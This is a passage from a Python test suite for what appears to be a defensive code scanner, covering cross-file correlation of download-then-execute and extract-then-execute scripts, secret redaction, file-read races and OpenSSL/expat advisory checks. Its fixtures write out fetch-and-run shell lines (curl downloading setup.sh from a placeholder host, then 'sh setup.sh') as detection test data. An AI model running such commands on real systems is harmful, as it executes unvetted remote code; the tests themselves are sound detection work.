        # extraction-heavy file and a 128-file manifest must still
        # correlate quickly.
        raw = b"tar -xzf tool.tar.gz\n" * 2000
        result, _ = self._bounded_execution_scan(bg.correlate_cross_file_archive_extract_execute, [raw, b"sh tool/install.sh\n"])
        self.assertEqual(len(result["correlations"]), 1)
        files = [b"tar -xzf tool%d.tar.gz\n" % i for i in range(127)]
        files.append(b"".join(b"sh tool%d/install.sh\n" % i for i in range(127)))
        result, _ = self._bounded_execution_scan(bg.correlate_cross_file_archive_extract_execute, files)
        self.assertEqual(len(result["correlations"]), 127)
        self.assertFalse(result["correlations_capped"])

    def test_cross_file_archive_correlations_capped_at_1000(self):
        # More than MAX_CORRELATIONS distinct file pairs: the list is
        # capped and the cap is declared, never silently truncated.
        files = [b"tar -xzf tool%d.tar.gz\n" % i for i in range(64)]
        execute_all = b"".join(b"sh tool%d/install.sh\n" % i for i in range(64))
        files.extend([execute_all] * 64)
        result = bg.correlate_cross_file_archive_extract_execute(files)
        self.assertEqual(len(result["correlations"]), bg.MAX_CORRELATIONS)
        self.assertTrue(result["correlations_capped"])

    def test_cross_file_archive_suppressed_when_execution_file_extracts_root(self):
        # G40 suppression, adopted for G43 from the start: a file that
        # extracts the root itself and then runs a script under it is
        # already covered by the G41 rule on that file — the correlation
        # only reports pairs the rules miss.
        files = [b"tar -xzf tool.tar.gz\n",
                 b"tar -xzf tool.tar.gz\nsh tool/install.sh\n"]
        self.assertEqual(
            bg.correlate_cross_file_archive_extract_execute(files)["correlations"], [])
        # Sensitivity control: the same extraction with an execution
        # file that does not extract the root itself still correlates.
        files = [b"tar -xzf tool.tar.gz\n",
                 b"sh tool/install.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_archive_extract_execute(files)["correlations"]],
            [{"extraction_file_index": 0, "execution_file_index": 1, "pairs": 1}])
        # A third file that only executes still correlates with each
        # extracting file, even though the second file extracts and runs
        # the root itself (its execution is the G41 shape, not a
        # correlation, but the third file's execution is unexplained).
        files = [b"tar -xzf tool.tar.gz\n",
                 b"tar -xzf tool.tar.gz\nsh tool/install.sh\n",
                 b"sh tool/install.sh\n"]
        self.assertEqual(
            [{key: item[key] for key in ("extraction_file_index", "execution_file_index", "pairs")}
             for item in bg.correlate_cross_file_archive_extract_execute(files)["correlations"]],
            [{"extraction_file_index": 0, "execution_file_index": 2, "pairs": 1},
             {"extraction_file_index": 1, "execution_file_index": 2, "pairs": 1}])

    def test_whole_benign_set_produces_no_cross_file_archive_correlation(self):
        # G43: the repo's own 64-file benign set taken as one workspace
        # produces no archive-extraction correlation — b03 extracts
        # tool-1.2.3.tar.gz but executes nothing, and the multi-file
        # pairs (b22+b23, b24+b25, b26+b27, b28+b29, b30+b31, b32+b33,
        # b34+b35, b36+b37, b38+b39, b49+b50, b51+b52, b53+b54) inspect or
        # run local tools only;
        # the three G50 single-file shapes, the three G55 single-file
        # shapes and the three G58 single-file shapes download and
        # inspect only and extract nothing. b56 extracts and runs jq on
        # data in the same file. b57/b58 download and source unrelated names.
        # A future benign fixture that extracts in one file and runs a
        # script from the extracted tree in another must either stay out
        # of the clean set or be recorded as a deliberate exception,
        # not silently pass.
        benign_dir = Path(bg.__file__).parent / "fixtures" / "benign"
        # Fixture scripts only: the directory README is documentation, not
        # a scanned fixture (it quotes rule patterns in prose).
        names = sorted(p.name for p in benign_dir.iterdir()
                       if p.is_file() and p.suffix in (".sh", ".py"))
        self.assertEqual(len(names), 64)
        raws = [(benign_dir / name).read_bytes() for name in names]
        result = bg.correlate_cross_file_archive_extract_execute(raws)
        self.assertEqual(result["correlations"], [])

    def test_scan_reports_cross_file_correlation(self):
        # G40: the correlation is wired into scan reports as a top-level
        # key. A download in one scanned file and the execution in
        # another is reported with manifest file indices; the report
        # never echoes filenames or matching text.
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh setup.sh\n")
        report = self.scan(["fetch.sh", "run.sh"])
        self.assertTrue(report["complete"])
        block = report["cross_file_correlations"]
        self.assertEqual(block["schema"], "bastionglass.cross-file-correlation.v1")
        self.assertEqual(block["status"], "correlated")
        self.assertFalse(block["partial"])
        self.assertEqual(block["files_correlated"], [0, 1])
        self.assertFalse(block["correlations_capped"])
        self.assertEqual(block["security_verdict"], "not_provided")
        self.assertEqual(block["correlations"],
                         [{"download_file_index": 0, "execution_file_index": 1,
                           "pairs": 1, "classification": "candidate_requires_review"}])
        self.assertNotIn("setup.sh", json.dumps(report))
        self.assertNotIn("fetch.sh", json.dumps(report))

    def test_scan_cross_file_correlation_negatives(self):
        # A download followed only by inspection in the other file, and
        # a download-and-execution inside one file (the G25 rule's shape),
        # produce no cross-file correlation in a real scan.
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\n")
        (self.project / "inspect.sh").write_text("#!/bin/sh\nsha256sum setup.sh\n")
        report = self.scan(["fetch.sh", "inspect.sh"])
        self.assertEqual(report["cross_file_correlations"]["status"], "correlated")
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_correlations"]["files_correlated"], [0, 1])
        (self.project / "both.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n")
        report = self.scan(["both.sh"])
        self.assertEqual(report["cross_file_correlations"]["correlations"], [])
        self.assertEqual([f["rule_id"] for f in report["files"][0]["findings"]],
                         ["code.split_download_and_execute_candidate"])

    def test_scan_cross_file_correlation_partial_scan_remaps_indices(self):
        # A file the scan cannot inspect is excluded, and the block says
        # so: correlations carry manifest indices, not positions in the
        # correlated subset.
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\n")
        (self.project / "bad.sh").write_bytes(b"\xff")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh setup.sh\n")
        report = self.scan(["fetch.sh", "bad.sh", "run.sh"])
        self.assertFalse(report["complete"])
        self.assertEqual(report["files"][1]["reason"], "unsupported_encoding")
        block = report["cross_file_correlations"]
        self.assertEqual(block["status"], "correlated")
        self.assertTrue(block["partial"])
        self.assertEqual(block["files_correlated"], [0, 2])
        self.assertEqual(block["correlations"],
                         [{"download_file_index": 0, "execution_file_index": 2,
                           "pairs": 1, "classification": "candidate_requires_review"}])

    def test_scan_cross_file_correlation_all_unreadable(self):
        # Nothing inspected means nothing correlated: the block reports
        # not_correlated with the fixed reason instead of failing the scan.
        (self.project / "bad.sh").write_bytes(b"\xff")
        report = self.scan(["bad.sh"])
        self.assertFalse(report["complete"])
        block = report["cross_file_correlations"]
        self.assertEqual(block["status"], "not_correlated")
        self.assertEqual(block["reason"], "invalid_correlation")
        self.assertEqual(block["correlations"], [])
        self.assertEqual(block["files_correlated"], [])
        self.assertTrue(block["partial"])

    def test_scan_cross_file_correlation_name_cap_rejected(self):
        # More than MAX_CORRELATION_NAMES distinct downloaded names: the
        # correlation refuses instead of correlating, and the scan still
        # completes with its per-file observations intact.
        files = []
        for index in range(128):
            name = f"fetch{index}.sh"
            lines = "".join(
                f"curl -o tool{index}_{j}.sh https://example.invalid/tool{index}_{j}.sh\n"
                for j in range(40))
            (self.project / name).write_text(lines)
            files.append(name)
        report = self.scan(files)
        self.assertTrue(report["complete"])
        block = report["cross_file_correlations"]
        self.assertEqual(block["status"], "not_correlated")
        self.assertEqual(block["reason"], "invalid_correlation")
        self.assertEqual(block["correlations"], [])
        self.assertFalse(block["partial"])

    def test_cross_file_correlation_affects_cli_exit_code(self):
        # A correlation is a candidate requiring review, so the CLI exits
        # 1 with one present and 0 without, on an otherwise clean runtime.
        import io
        from contextlib import redirect_stdout
        (self.project / "fetch.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh setup.sh\n")
        (self.project / "inspect.sh").write_text("#!/bin/sh\nsha256sum setup.sh\n")
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.sqlite3, "sqlite_version_info", (3, 54, 0)), \
             patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.10"), \
             patch.object(bg.expat, "version_info", (2, 11, 0)):
            output = io.StringIO()
            with redirect_stdout(output):
                code = bg.main(["--workspace", str(self.workspace), "--project", "project",
                                "--file", "fetch.sh", "--file", "run.sh"])
            self.assertEqual(code, 1)
            self.assertEqual(len(json.loads(output.getvalue())["cross_file_correlations"]["correlations"]), 1)
            output = io.StringIO()
            with redirect_stdout(output):
                code = bg.main(["--workspace", str(self.workspace), "--project", "project",
                                "--file", "fetch.sh", "--file", "inspect.sh"])
            self.assertEqual(code, 0)

    def test_scan_reports_cross_file_archive_correlation(self):
        # G46: the archive correlation is wired into scan reports as a
        # top-level key. An extraction in one scanned file and an
        # execution under the extracted tree in another is reported with
        # manifest file indices; the report never echoes root names or
        # filenames.
        (self.project / "extract.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh tool-1.2.3/install.sh\n")
        report = self.scan(["extract.sh", "run.sh"])
        self.assertTrue(report["complete"])
        block = report["cross_file_archive_correlations"]
        self.assertEqual(block["schema"], "bastionglass.cross-file-archive-correlation.v1")
        self.assertEqual(block["status"], "correlated")
        self.assertFalse(block["partial"])
        self.assertEqual(block["files_correlated"], [0, 1])
        self.assertFalse(block["correlations_capped"])
        self.assertEqual(block["security_verdict"], "not_provided")
        self.assertEqual(block["correlations"],
                         [{"extraction_file_index": 0, "execution_file_index": 1,
                           "pairs": 1, "classification": "candidate_requires_review"}])
        self.assertNotIn("tool-1.2.3", json.dumps(report))
        self.assertNotIn("extract.sh", json.dumps(report))

    def test_scan_cross_file_archive_correlation_negatives(self):
        # An extraction followed only by inspection in the other file,
        # and an extraction-and-execution inside one file (the G41
        # rule's shape), produce no cross-file archive correlation in a
        # real scan.
        (self.project / "extract.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\n")
        (self.project / "inspect.sh").write_text("#!/bin/sh\nsha256sum tool-1.2.3/install.sh\n")
        report = self.scan(["extract.sh", "inspect.sh"])
        self.assertEqual(report["cross_file_archive_correlations"]["status"], "correlated")
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
        self.assertEqual(report["cross_file_archive_correlations"]["files_correlated"], [0, 1])
        (self.project / "both.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\nsh tool-1.2.3/install.sh\n")
        report = self.scan(["both.sh"])
        self.assertEqual(report["cross_file_archive_correlations"]["correlations"], [])
        self.assertEqual([f["rule_id"] for f in report["files"][0]["findings"]],
                         ["code.archive_extract_and_execute_candidate"])

    def test_scan_cross_file_archive_correlation_partial_scan_remaps_indices(self):
        # A file the scan cannot inspect is excluded, and the block says
        # so: correlations carry manifest indices, not positions in the
        # correlated subset.
        (self.project / "extract.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\n")
        (self.project / "bad.sh").write_bytes(b"\xff")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh tool-1.2.3/install.sh\n")
        report = self.scan(["extract.sh", "bad.sh", "run.sh"])
        self.assertFalse(report["complete"])
        self.assertEqual(report["files"][1]["reason"], "unsupported_encoding")
        block = report["cross_file_archive_correlations"]
        self.assertEqual(block["status"], "correlated")
        self.assertTrue(block["partial"])
        self.assertEqual(block["files_correlated"], [0, 2])
        self.assertEqual(block["correlations"],
                         [{"extraction_file_index": 0, "execution_file_index": 2,
                           "pairs": 1, "classification": "candidate_requires_review"}])

    def test_scan_cross_file_archive_correlation_all_unreadable(self):
        # Nothing inspected means nothing correlated: the block reports
        # not_correlated with the fixed reason instead of failing the scan.
        (self.project / "bad.sh").write_bytes(b"\xff")
        report = self.scan(["bad.sh"])
        self.assertFalse(report["complete"])
        block = report["cross_file_archive_correlations"]
        self.assertEqual(block["status"], "not_correlated")
        self.assertEqual(block["reason"], "invalid_correlation")
        self.assertEqual(block["correlations"], [])
        self.assertEqual(block["files_correlated"], [])
        self.assertTrue(block["partial"])

    def test_scan_cross_file_archive_correlation_root_cap_rejected(self):
        # More than MAX_CORRELATION_NAMES distinct extraction roots: the
        # correlation refuses instead of correlating, and the scan still
        # completes with its per-file observations intact.
        files = []
        for index in range(128):
            name = f"extract{index}.sh"
            lines = "".join(
                f"tar -xzf tool{index}_{j}.tar.gz\n" for j in range(40))
            (self.project / name).write_text(lines)
            files.append(name)
        report = self.scan(files)
        self.assertTrue(report["complete"])
        block = report["cross_file_archive_correlations"]
        self.assertEqual(block["status"], "not_correlated")
        self.assertEqual(block["reason"], "invalid_correlation")
        self.assertEqual(block["correlations"], [])
        self.assertFalse(block["partial"])

    def test_cross_file_archive_correlation_affects_cli_exit_code(self):
        # An archive correlation is a candidate requiring review, so the
        # CLI exits 1 with one present and 0 without, on an otherwise
        # clean runtime.
        import io
        from contextlib import redirect_stdout
        (self.project / "extract.sh").write_text(
            "#!/bin/sh\ntar -xzf tool-1.2.3.tar.gz\n")
        (self.project / "run.sh").write_text("#!/bin/sh\nsh tool-1.2.3/install.sh\n")
        (self.project / "inspect.sh").write_text("#!/bin/sh\nsha256sum tool-1.2.3/install.sh\n")
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.sqlite3, "sqlite_version_info", (3, 54, 0)), \
             patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.10"), \
             patch.object(bg.expat, "version_info", (2, 11, 0)):
            output = io.StringIO()
            with redirect_stdout(output):
                code = bg.main(["--workspace", str(self.workspace), "--project", "project",
                                "--file", "extract.sh", "--file", "run.sh"])
            self.assertEqual(code, 1)
            self.assertEqual(len(json.loads(output.getvalue())["cross_file_archive_correlations"]["correlations"]), 1)
            output = io.StringIO()
            with redirect_stdout(output):
                code = bg.main(["--workspace", str(self.workspace), "--project", "project",
                                "--file", "extract.sh", "--file", "inspect.sh"])
            self.assertEqual(code, 0)

    def test_missing_file_error_is_fixed_and_redacted(self):
        report = self.scan(["private-name.py"])
        self.assertFalse(report["complete"])
        self.assertNotIn("private-name", json.dumps(report))
        self.assertEqual(report["files"][0]["reason"], "file_unavailable")

    def test_manifest_bounds_and_types(self):
        for files in ([], ["safe.py"] * 129, ["safe.py", "safe.py"], [None], [[]], "safe.py"):
            with self.assertRaises(bg.BoundaryError):
                bg.scan(str(self.workspace), "project", files)

    def test_file_size_cap(self):
        (self.project / "large.py").write_bytes(b"a" * (bg.MAX_FILE_BYTES + 1))
        self.assertEqual(self.scan(["large.py"])["files"][0]["reason"], "file_limit")

    def test_read_limit_checks(self):
        for value in (-1, True, bg.MAX_FILE_BYTES + 1):
            with self.assertRaises(bg.BoundaryError):
                self.read("safe.py", value)

    def test_total_cap_marks_incomplete(self):
        files = []
        for index in range(17):
            name = f"source{index}.py"
            (self.project / name).write_bytes(b"a" * bg.MAX_FILE_BYTES)
            files.append(name)
        report = self.scan(files)
        self.assertFalse(report["complete"])
        self.assertEqual(report["bytes_read"], bg.MAX_TOTAL_BYTES)
        self.assertEqual(report["files"][-1]["reason"], "file_limit")

    def test_invalid_utf8_and_nul_are_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(raw)

    def test_secret_candidates_never_echo_value(self):
        secret = "synthetic_" + "X" * 32
        raw = ("api_key = '" + secret + "'\n").encode()
        report = bg.inspect_source(raw)
        self.assertEqual(report["findings"][0]["rule_id"], "secret.literal_credential_candidate")
        self.assertNotIn(secret, json.dumps(report))

    def test_private_key_marker_candidate(self):
        raw = ("-----BEGIN " + "PRIVATE KEY-----\nsynthetic only").encode()
        self.assertEqual(bg.inspect_source(raw)["findings"][0]["rule_id"], "secret.private_key_marker")

    def test_code_heuristics_are_candidates_not_malware(self):
        snippets = ["eval" + "('1')", "subprocess.run('x', shell=" + "True)", "pickle." + "loads(b'x')", "get('x', verify=" + "False)"]
        for snippet in snippets:
            report = bg.inspect_source(snippet.encode())
            self.assertTrue(report["findings"])
            self.assertTrue(all(x["classification"] == "candidate_requires_review" for x in report["findings"]))

    def test_comments_can_be_false_positives(self):
        report = bg.inspect_source(("# documentation: " + "eval" + "('x')").encode())
        self.assertTrue(report["findings"])

    def test_obfuscated_example_is_explicit_detection_limit(self):
        report = bg.inspect_source(b"operation = 'e' + 'val'\n")
        self.assertEqual(report["findings"], [])

    def test_opened_descriptor_survives_path_replacement_without_following_link(self):
        original_read = os.read
        changed = False
        def replace_then_read(fd, count):
            nonlocal changed
            if not changed:
                changed = True
                (self.project / "safe.py").rename(self.project / "old.py")
                (self.project / "safe.py").symlink_to("/nonexistent/outside.py")
            return original_read(fd, count)
        with patch.object(bg.os, "read", replace_then_read):
            # Rename may update ctime and trigger conservative race rejection.
            try:
                content = self.read("safe.py")
            except bg.BoundaryError as exc:
                self.assertEqual(str(exc), "file_changed_during_read")
            else:
                self.assertEqual(content, b"print('synthetic')\n")

    def test_content_mutation_during_read_is_rejected(self):
        original_read = os.read
        changed = False
        def mutate_then_read(fd, count):
            nonlocal changed
            if not changed:
                changed = True
                (self.project / "safe.py").write_text("changed and longer content\n")
            return original_read(fd, count)
        with patch.object(bg.os, "read", mutate_then_read), self.assertRaisesRegex(bg.BoundaryError, "file_changed_during_read"):
            self.read("safe.py")

    def test_symlink_swap_before_open_is_rejected(self):
        original_open = os.open
        def swap(path, flags, *args, **kwargs):
            if path == "safe.py":
                (self.project / "safe.py").unlink()
                (self.project / "safe.py").symlink_to("/nonexistent/private.py")
            return original_open(path, flags, *args, **kwargs)
        # Open the directory first; platform capability checks must see original os.open.
        with bg.open_workspace(str(self.workspace)) as w, bg.open_project(w, "project") as p:
            with patch.object(bg.os, "open", swap), self.assertRaisesRegex(bg.BoundaryError, "file_unavailable"):
                bg.read_source(p, "safe.py")

    def test_hash_baseline_is_read_only_and_explicit(self):
        report = self.scan()
        baseline = {"manifest_sha256": report["manifest_sha256"], "hashes": [report["files"][0]["sha256"]]}
        self.assertEqual(bg.compare_baseline(report, baseline)["status"], "hashes_match")
        (self.project / "safe.py").write_text("changed\n")
        result = bg.compare_baseline(self.scan(), baseline)
        self.assertEqual(result["changed_file_indices"], [0])
        self.assertEqual(result["trust"], "matching_hashes_do_not_establish_safety")

    def test_baseline_scope_or_incomplete_cannot_match(self):
        report = self.scan()
        baseline = {"manifest_sha256": "0" * 64, "hashes": [report["files"][0]["sha256"]]}
        self.assertEqual(bg.compare_baseline(report, baseline)["status"], "not_comparable")
        for invalid in ({}, [], {"manifest_sha256": "x", "hashes": []}):
            with self.assertRaises(bg.BoundaryError):
                bg.compare_baseline(report, invalid)

    def test_failed_read_bytes_still_count_against_total_budget(self):
        original_read = os.read
        changed = False
        def mutate_after_read(fd, count):
            nonlocal changed
            content = original_read(fd, count)
            if not changed:
                changed = True
                (self.project / "safe.py").write_text("mutated source during scan\n")
            return content
        with patch.object(bg.os, "read", mutate_after_read):
            report = self.scan()
        self.assertFalse(report["complete"])
        self.assertGreater(report["bytes_read"], 0)
        self.assertLessEqual(report["bytes_read"], bg.MAX_TOTAL_BYTES)

    def test_invalid_cli_arguments_are_redacted(self):
        import io
        from contextlib import redirect_stderr
        output = io.StringIO()
        with redirect_stderr(output), self.assertRaises(SystemExit):
            bg.main(["--unknown", "synthetic-sensitive-marker"])
        self.assertNotIn("synthetic-sensitive-marker", output.getvalue())
        self.assertIn("invalid_cli_arguments", output.getvalue())

    def test_runtime_observation_labels_backports_and_coverage_unknown(self):
        observation = bg.runtime_observation()
        self.assertRegex(observation["python"], r"^\d+\.\d+\.\d+$")
        expected_evidence = {"python": "2026-12-08", "expat": "2026-12-08", "openssl": "2026-12-08", "sqlite": "2026-12-08"}
        for advisory in observation["advisories"]:
            self.assertEqual(advisory["vendor_backports"], "unknown")
            self.assertTrue(advisory["not_a_comprehensive_vulnerability_assessment"])
            self.assertEqual(advisory["evidence_checked_on"], expected_evidence[advisory["component"]])

    def test_advisory_snapshot_freshness_window(self):
        from datetime import date
        self.assertEqual(bg._snapshot_freshness("2026-10-30", today=date(2026, 11, 27)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-10-30", today=date(2026, 12, 14)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-10-30", today=date(2026, 12, 15)), "advisory_snapshot_stale")
        self.assertEqual(bg._snapshot_freshness("not-a-date", today=date(2026, 11, 27)), "advisory_snapshot_date_unknown")
        self.assertEqual(bg._snapshot_freshness(None, today=date(2026, 11, 27)), "advisory_snapshot_date_unknown")

    def test_g4_snapshot_evidence_refreshed_and_window(self):
        from datetime import date
        observation = bg.runtime_observation()
        for advisory in observation["advisories"]:
            if advisory["component"] == "sqlite":
                self.assertEqual(advisory["evidence_checked_on"], "2026-12-08")
            elif advisory["component"] == "openssl":
                self.assertEqual(advisory["evidence_checked_on"], "2026-12-08")
            elif advisory["component"] == "expat":
                self.assertEqual(advisory["evidence_checked_on"], "2026-12-08")
            else:
                self.assertEqual(advisory["evidence_checked_on"], "2026-12-08")
        self.assertEqual(bg._snapshot_freshness("2026-11-27", today=date(2026, 11, 27)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-11-27", today=date(2027, 1, 11)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-11-27", today=date(2027, 1, 12)), "advisory_snapshot_stale")
        self.assertEqual(bg._snapshot_freshness("2026-11-28", today=date(2026, 11, 28)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-11-28", today=date(2027, 1, 12)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-11-28", today=date(2027, 1, 13)), "advisory_snapshot_stale")
        self.assertEqual(bg._snapshot_freshness("2026-12-01", today=date(2026, 12, 1)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-12-01", today=date(2027, 1, 15)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-12-01", today=date(2027, 1, 16)), "advisory_snapshot_stale")
        self.assertEqual(bg._snapshot_freshness("2026-12-02", today=date(2026, 12, 2)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-12-02", today=date(2027, 1, 16)), "advisory_snapshot_current")
        self.assertEqual(bg._snapshot_freshness("2026-12-02", today=date(2027, 1, 17)), "advisory_snapshot_stale")

    def test_g20_expat_2110_boundary(self):
        for version, expected in (((2, 11, 0), "no_older_version_flag_for_this_rule"),
                                   ((2, 11, 1), "no_older_version_flag_for_this_rule"),
                                   ((2, 10, 0), "patch_status_review_required"),
                                   ((2, 9, 0), "patch_status_review_required"),
                                   ((2, 6, 1), "patch_status_review_required")):
            with self.subTest(version=version):
                result = bg.expat_advisory_observation(version)
                self.assertEqual(result["status"], expected)
                self.assertEqual(result["observed_version"], ".".join(map(str, version)))
                self.assertEqual(result["upstream_fixed_version"], "2.11.0")
                self.assertEqual(result["covered_series"], "2")
                self.assertEqual(result["source"], "https://github.com/libexpat/libexpat/releases/latest")
        # The runtime observation carries the same boundary for the linked library.
        with patch.object(bg.expat, "version_info", (2, 10, 0)):
            observation = bg.runtime_observation()
        advisory = next(item for item in observation["advisories"] if item["component"] == "expat")
        self.assertEqual(advisory["status"], "patch_status_review_required")
        self.assertEqual(observation["expat"], "2.10.0")

    def test_g20_expat_advisory_set(self):
        result = bg.expat_advisory_observation((2, 11, 0))
        self.assertEqual(result["status"], "no_older_version_flag_for_this_rule")
        self.assertEqual(result["source"], "https://github.com/libexpat/libexpat/releases/latest")
        self.assertEqual(result["evidence_checked_on"], "2026-12-08")
        self.assertEqual(result["observation_source"], "python_expat_linked_library")
        self.assertEqual(result["upstream_fixed_version"], "2.11.0")
        self.assertEqual(result["upstream_fixed_version_status"], "released 2026-11-23")
        for cve in ("CVE-2026-124317", "CVE-2026-128241", "CVE-2026-134703", "CVE-2026-137992"):
            self.assertIn(cve, result["advisory_id"])
        self.assertIn("no released fixed version verified", result["unresolved_advisory_note"])
        self.assertEqual(result["unresolved_advisory_source"], "https://github.com/libexpat/libexpat/pull/1537")
        # The 2.10.0 CVE set is superseded, not carried forward.
        for cve in ("CVE-2026-113351", "CVE-2026-115506", "CVE-2026-117610", "CVE-2026-118370"):
            self.assertNotIn(cve, result["advisory_id"])
        # CVE-2026-128241 is an xmlwf CLI-tool issue, not a library issue:
        # it must not be cleared by the library boundary.
        self.assertIn("CVE-2026-128241", result["cli_tool_note"])
        self.assertIn("xmlwf", result["cli_tool_note"])
        self.assertEqual(result["vendor_backports"], "unknown")
        self.assertEqual(result["application_exposure"], "unknown")

    def test_g20_expat_other_series_and_unparseable_not_echoed(self):
        for version in ((1, 6, 2), (3, 0, 0)):
            with self.subTest(version=version):
                result = bg.expat_advisory_observation(version)
                self.assertEqual(result["status"], "unknown_series_not_covered")
        for value in (None, 211, "2.11.0", (2, 11), (2, 11, 0, 1), (2.0, 11, 0),
                      (2, 11, -1), (2, 11, 1000), (2, 11, "0"), "2.6.1 /private/synthetic-marker"):
            with self.subTest(value=value):
                result = bg.expat_advisory_observation(value)
                self.assertEqual(result["status"], "unknown_unparseable_version")
                self.assertEqual(result["observed_version"], "unknown")
                self.assertNotIn("synthetic-marker", json.dumps(result))

    def _check_advisory_window(self, observe, cases):
        from datetime import datetime, timezone

        for day, freshness in (("2026-12-07", "date_unknown"), ("2026-12-08", "current"),
                               ("2027-01-22", "current"), ("2027-01-23", "stale")):
            for version, status in cases:
                with self.subTest(day=day, version=version), patch.object(bg, "datetime", wraps=datetime) as clock:
                    clock.now.return_value = datetime.fromisoformat(day).replace(tzinfo=timezone.utc)
                    result = observe(version)
                    clock.now.assert_called_once_with(timezone.utc)
                    self.assertEqual(result["evidence_checked_on"], "2026-12-08")
                    self.assertEqual(result["snapshot_freshness"], "advisory_snapshot_" + freshness)
                    self.assertEqual(result["status"], status)

    def test_g20_expat_evidence_date_and_freshness_window(self):
        self._check_advisory_window(bg.expat_advisory_observation, (
            ((2, 10, 0), "patch_status_review_required"),
            ((2, 11, 0), "no_older_version_flag_for_this_rule"),
            ((2, 11), "unknown_unparseable_version"),
            ((2, 11, 1000), "unknown_unparseable_version"),
        ))

    def test_g20_expat_runtime_uses_linked_library(self):
        with patch.object(bg.expat, "version_info", (2, 10, 0)):
            report = bg.runtime_observation()
        result = next(item for item in report["advisories"] if item["component"] == "expat")
        self.assertEqual(report["expat"], "2.10.0")
        self.assertEqual(result["observation_source"], "python_expat_linked_library")
        self.assertEqual(result["status"], "patch_status_review_required")

    def test_g20_expat_review_flag_affects_cli_exit_without_vulnerability_verdict(self):
        import io
        from contextlib import redirect_stdout
        with patch.object(bg.sys, "version_info", (3, 12, 16)), \
             patch.object(bg.sqlite3, "sqlite_version_info", (3, 54, 0)), \
             patch.object(bg.ssl, "OPENSSL_VERSION", "OpenSSL 3.5.10"):
            for version, expected in (((2, 10, 0), 1), ((2, 11, 0), 0)):
                output = io.StringIO()
                with patch.object(bg.expat, "version_info", version), redirect_stdout(output):
                    code = bg.main(["--workspace", str(self.workspace), "--project", "project", "--file", "safe.py"])
                self.assertEqual(code, expected)
                self.assertEqual(json.loads(output.getvalue())["security_verdict"], "not_provided")

    def test_g70_openssl_announced_fixes_separate_from_released(self):
        for version in ("3.5.9", "3.5.10", "3.5.11", "3.5.12", "3.6.0"):
            result = bg.openssl_advisory_observation("OpenSSL " + version)
            watch = result["pending_advisory"]
            self.assertEqual(watch["release_status"], "announced_release_unverified")
            self.assertEqual(watch["announced_fixed_version"], "3.5.11")
            self.assertEqual(watch["scheduled_for"], "2027-01-26")
            self.assertEqual(watch["checked_on"], "2026-12-30")
            self.assertEqual(watch["severity"], "Low")
            self.assertIn("3.5.10 does not address", watch["note"])
            self.assertEqual(result["vendor_backports"], "unknown")
            self.assertEqual(result["application_exposure"], "unknown")
            self.assertEqual(result["upstream_fixed_version"], "3.5.10")
            self.assertEqual(result["upstream_fixed_version_status"], "released 2026-12-01")
            for day, ids in (("22", (95690, 120664)), ("29", (72896, 107495, 133887, 136763))):
                url = f"https://openssl-library.org/news/secadv/202612{day}.txt"
                self.assertEqual(watch["sources"][url], [f"CVE-2026-{n}" for n in ids])
                for cve in watch["sources"][url]:
                    self.assertNotIn(cve, result["advisory_id"])
            self.assertNotIn("CVE-2026-121481", json.dumps(result))

    def test_g70_openssl_unknown_inputs_preserve_only_static_watch(self):
        unknown = bg.openssl_advisory_observation(None)
        self.assertEqual(unknown["status"], "unknown_unparseable_version")
        self.assertEqual(unknown["vendor_backports"], "unknown")
        self.assertEqual(unknown["pending_advisory"],
                         bg.openssl_advisory_observation("OpenSSL 3.5.10")["pending_advisory"])
        for value in ("OpenSSL 3.5.10-vendor", "OpenSSL 3.5.11-rc1", "OpenSSL 3.5.11\n",
                      "OpenSSL 3.5.１１", "OpenSSL 3.5.11".ljust(81), "9" * 1000000, b"3.5.11"):
            self.assertEqual(bg.openssl_advisory_observation(value), unknown)

    def test_g12_openssl_release_day_advisory_set(self):
        result = bg.openssl_advisory_observation("OpenSSL 3.5.10")
        self.assertEqual(result["status"], "no_older_version_flag_for_this_rule")
        self.assertEqual(result["source"], "https://openssl-library.org/news/secadv/20261201.txt")
        self.assertEqual(result["evidence_checked_on"], "2026-12-08")
        self.assertEqual(result["upstream_fixed_version_status"], "released 2026-12-01")
        # Thirteen Low issues for the 3.5 series, across the four advisories:
